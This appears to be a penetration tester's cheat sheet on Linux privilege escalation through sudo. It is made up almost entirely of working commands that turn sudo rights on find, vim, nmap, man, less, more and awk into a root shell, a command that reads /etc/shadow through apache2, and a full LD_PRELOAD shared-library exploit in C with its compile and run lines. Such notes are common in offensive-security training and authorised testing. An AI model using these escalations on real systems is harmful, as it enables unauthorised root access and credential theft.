# SUDO

Things to review:

- What commands can a user run
- Can you modify any of these binaries or files?
- NOPASSWD
  - Don't need to know the password
- LD_PRELOAD
- What commands can be run 

`root ALL=(ALL) ALL`



### List Sudo Priveleges

`sudo -l `

### Command Privilege Escalation

```
##Find Command
sudo find /etc/passwd -exec /bin/sh \;
sudo find /bin -name nano -exec /bin/sh \;

##Vim
sudo vim -c '!sh'

##nmap
sudo nmap --interactive 
nmap> !sh

```

echo "os.execute('/bin/sh')" > /tmp/shell.nse &&

sudo nmap --script=/tmp/shell.nse

##man

sudo man man 

!sh

##Less/More

sudo less /file

sudo more /file

!sh

##Awk

sudo awk 'BEGIN {system("/bin/sh")}'

#Apache

sudo apache2 -f /etc/shadow

### LD_PRELOAD

`Defaults		env_keep += LD_PRELOAD`

```
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
	unsetenv("LD_PRELOAD");
	setgid(0);
	setuid(0);
	system("/bin/sh");
}


```

To compile:



`gcc -fPIC -shared -o shell.so shell.c -nostartfiles `

To execute:

`sudo LD_PRELOAD=/tmp/shell.so find `